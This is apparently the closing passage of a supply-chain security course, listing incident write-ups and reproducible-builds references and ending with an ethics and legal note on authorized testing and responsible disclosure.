- Incident write-ups: Mandiant/FireEye on SUNBURST, CrowdStrike on SUNSPOT; Codecov's security update (April 2021); Andres Freund's oss-security post on xz (March 29, 2024) and Russ Cox's "Timeline of the xz open source attack"; StepSecurity and CISA alerts on tj-actions/changed-files (CVE-2025-30066); the npm advisories for event-stream and ua-parser-js; Adnan Khan's research on GitHub Actions cache poisoning.
- reproducible-builds.org (documentation, `SOURCE_DATE_EPOCH`, diffoscope); Ken Thompson, "Reflections on Trusting Trust" (1984); David A. Wheeler, "Diverse Double-Compiling".
- Google, "Software Supply Chain Security" papers and the SLSA origin (Binary Authorization for Borg).

## Ethics & legal note
Supply-chain techniques hit *other people's* systems by design. A "harmless test package" published to npm or PyPI runs on every machine that installs it, including ones belonging to companies that never agreed to be tested. Practice only with these offline labs, private registries you control (Verdaccio, devpi, a local Artifactory), and repositories you own. Never publish packages that collect data from installers, never squat names to "prove a point", and don't open PRs that exploit CI workflows on projects you don't own. Report CI and package vulnerabilities through the project's security policy or the registry's security team (security@npmjs.com, PyPI's security reporting, GitHub's Security Lab), and get explicit written authorization (scope, registries, data handling) before any engagement that touches real dependencies or pipelines. Dependency-confusion research has earned bounties when the targets were in scope of their programs and the payloads only sent a minimal, non-sensitive callback (hostname, no secrets). Outside an authorized program, the same actions can break laws such as the CFAA and the Computer Misuse Act.
